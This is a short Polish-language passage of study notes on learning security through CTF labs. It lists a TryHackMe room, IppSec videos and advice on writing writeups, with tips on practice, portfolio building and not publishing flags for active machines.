- lab: TryHackMe — Pickle Rick | https://tryhackme.com/room/picklerick
- film: IppSec — baza filmów z maszyn | https://ippsec.rocks
- artykuł: Jak pisać dobre writeupy | https://www.youtube.com/results?search_query=how+to+write+ctf+writeup
### Zapamiętaj
- Prawdziwa nauka jest w 20 minutach „utknięcia” przed zajrzeniem do rozwiązania.
- Writeup zmusza do zrozumienia; publikowanie buduje portfolio. Nigdy nie publikuj flag i rozwiązań aktywnych maszyn.
### Zanotuj
- Lista „czego mi brakowało” z każdej maszyny — to Twój plan powtórek.
- Linki do opublikowanych writeupów (dodaj je też w zakładce Portfolio).
